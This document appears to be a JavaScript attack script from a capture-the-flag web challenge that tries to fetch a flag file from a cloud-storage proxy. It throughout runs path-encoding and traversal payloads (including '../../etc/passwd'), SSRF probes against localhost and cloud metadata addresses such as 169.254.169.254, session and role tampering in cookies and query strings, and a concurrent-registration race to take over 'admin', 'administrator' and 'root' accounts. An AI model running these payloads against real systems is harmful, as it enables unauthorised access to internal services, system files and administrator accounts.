import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 60)])[1];
const show = async (label, path, opt = {}) => {
  const r = await req(path, opt);
  console.log(String(r.status).padEnd(4), label.padEnd(52), code(r.text), r.text.length > 200 ? '| ' + r.text.replace(/\s+/g, ' ').slice(0, 90) : '');
  return r;
};

console.log('=== 1. decode-layer matrix around the real key ===');
const keys = [
  'flag-part2.txt',
  '%66lag-part2.txt',
  '%2566lag-part2.txt',
  '%252566lag-part2.txt',
  'flag-part2%2Etxt',
  'flag-part2%252Etxt',
  '%66%6C%61%67-part2.txt',
  'FLAG-PART2.TXT',
  'Flag-Part2.txt',
  'flag-part2.txt%00.png',
  'flag-part2.txt/.',
  'flag-part2.txt%20',
  'flag-part2.txt.',
  './flag-part2.txt',
  '.%2fflag-part2.txt',
  '%2e/flag-part2.txt',
  'sub/../flag-part2.txt',
  'sub%2f..%2fflag-part2.txt',
  '../blog-assets-1250000000/flag-part2.txt',
  'x/../../flag-part2.txt',
];
for (const k of keys) await show(k, `/cos/${B}/${k}`);

console.log('\n=== 2. bucket slot as host / misc (SSRF shape) ===');
for (const b of ['127.0.0.1', 'localhost', '127.0.0.1:80', 'metadata.tencentyun.com', '169.254.169.254', 'blog-assets-1250000000.cos.ap-guangzhou.myqcloud.com', '%62log-assets-1250000000'])
  await show(b, `/cos/${b}/flag-part2.txt`);

console.log('\n=== 3. sid as path / traversal ===');
for (const s of ['../admin', '../administrator', '../../etc/passwd', 'admin', './admin', '..%2fadmin'])
  await show('sid=' + s, `/cos/${B}/flag-part2.txt`, { headers: { Cookie: 'sid=' + s } });

console.log('\n=== 4. query-carried sid / token ===');
for (const q of ['?sid=admin', '?session=admin', '?key=admin', '?role=admin', '?user=admin'])
  await show(q, `/cos/${B}/flag-part2.txt${q}`);

console.log('\n=== 5. RACE: concurrent register of "admin" with known password ===');
const PW = 'pwn123456';
const N = 24;
const one = () => req('/api/register', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: 'admin', password: PW }) });
const rs = await Promise.all(Array.from({ length: N }, one));
const tally = {};
for (const r of rs) tally[r.status] = (tally[r.status] || 0) + 1;
console.log('  statuses:', JSON.stringify(tally));
for (const r of rs) if (r.status === 200) console.log('  >> 200 body:', r.text, 'cookie:', (r.headers['set-cookie'] || '').slice(0, 60));

const l = await req('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: 'admin', password: PW }) });
const sid = (l.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
console.log('  login admin/' + PW + ' ->', l.status, l.text.slice(0, 60));
if (sid) {
  console.log('  me:', (await req('/api/me', { sid })).text);
  const c = await req(`/cos/${B}/flag-part2.txt`, { sid });
  console.log('  cos:', c.status, c.text.slice(0, 200));
}

console.log('\n=== 6. same race on administrator / root ===');
for (const u of ['administrator', 'root']) {
  const rr = await Promise.all(Array.from({ length: 12 }, () => req('/api/register', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: PW }) })));
  const t = {}; for (const r of rr) t[r.status] = (t[r.status] || 0) + 1;
  const ok = rr.find(r => r.status === 200);
  console.log('  ' + u, JSON.stringify(t), ok ? 'WIN ' + ok.text : '');
  if (ok) {
    const lg = await req('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: PW }) });
    const s2 = (lg.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
    console.log('    login:', lg.status, 'me:', s2 ? (await req('/api/me', { sid: s2 })).text : '-');
    if (s2) console.log('    cos:', code((await req(`/cos/${B}/flag-part2.txt`, { sid: s2 })).text));
  }
}
